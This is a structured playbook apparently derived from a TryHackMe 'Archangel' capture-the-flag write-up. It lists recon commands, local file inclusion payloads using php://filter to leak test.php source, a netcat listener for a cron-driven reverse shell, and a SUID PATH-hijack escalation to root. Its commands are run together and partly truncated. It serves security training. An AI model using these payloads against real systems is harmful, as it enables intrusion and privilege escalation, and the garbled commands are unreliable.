# Archangel - TryHackMe writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0F5E72148A004FE0`
> Repository: Esther7171/TryHackMe-Walkthroughs
> Original path: Room/Archangel/readme.md
> Source: https://github.com/Esther7171/TryHackMe-Walkthroughs/blob/138c0c2c34de41237df1170ed20b355e15193173/Room/Archangel/readme.md
> License: BSD
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

A well known security solutions company seems to be doing some testing on their live machine. Best time to exploit it. Answer the questions below

## Concept

A well known security solutions company seems to be doing some testing on their live machine. Best time to exploit it. Answer the questions below

## Objective

Reproduce the documented solution for Archangel - TryHackMe writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Connect to openvpn and deploy the machine
- Find a different hostname
- Find flag 1
- Look for a page under development

## Tools

nmap, dirb, curl, netcat, python

## Phases

### analysis: Connect to openvpn and deploy the machine

Perform the documented Connect to openvpn and deploy the machine step.

**Expected:** No answer needed

### analysis: Find a different hostname

nmap -sC -sV -A -p- $IP dirsearch -u -w /usr/share/wordlists/dirb/common.tx curl -s | grep ".thm"

**Expected:** mafialive.thm

### flag_recovery: Find flag 1

echo " mafialive.thm" | sudo tee -a /etc/hosts curl -s http://mafialive.thm/

Documented artifact:
<REDACTED_FLAG>

### analysis: Look for a page under development

curl -s http://mafialive.thm/robots.txt

**Expected:** test.php

### flag_recovery: Find flag 2

curl -s http://mafialive.thm/test.php?view=/var/www/html/development_testing/mrrobot.php curl -s http://mafialive.thm/test.php?view=/var/www/html/development_testing/test.php curl -s http://mafialive.thm/test.php?view=php://filter/convert.base64-encode/resource=/var/www/html/development_testing/test.php echo "CQo8IURPQ1RZUEUgSFRNTD4KPGh0bWw+Cgo8aGVhZD4KICAgIDx0aXRsZT5JTkNMVURFPC90aXRsZT4KICAgIDxoMT5UZXN0IFBhZ2UuIE5vdCB0byBiZSBEZXBsb3llZDwvaDE+CiAKICAgIDwvYnV0dG9uPjwvYT4gPGEgaHJlZj0iL3Rlc3QucGhwP

Documented artifact:
<REDACTED_FLAG>

### flag_recovery: cat user.txt

Perform the documented cat user.txt step.

Documented artifact:
<REDACTED_FLAG>

### flag_recovery: Get User 2 flag

cat /etc/crontab nc -lvnp 4445 ls -la cat helloworld.sh cd secret ls cat user2.txt

Documented artifact:
<REDACTED_FLAG>

### flag_recovery: Root the machine and find the root flag

find /* -type f -perm -u=s 2>/dev/null touch cp nano cp cat cp !/bin/bash /bin/bash chmod +x cp export PATH=/home/archangel/secret:<REDACTED_SECRET> ./backup cat /root/root.txt

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `Esther7171/TryHackMe-Walkthroughs`
- Path: `Room/Archangel/readme.md`
- Commit: `138c0c2c34de41237df1170ed20b355e15193173`
- URL: https://github.com/Esther7171/TryHackMe-Walkthroughs/blob/138c0c2c34de41237df1170ed20b355e15193173/Room/Archangel/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
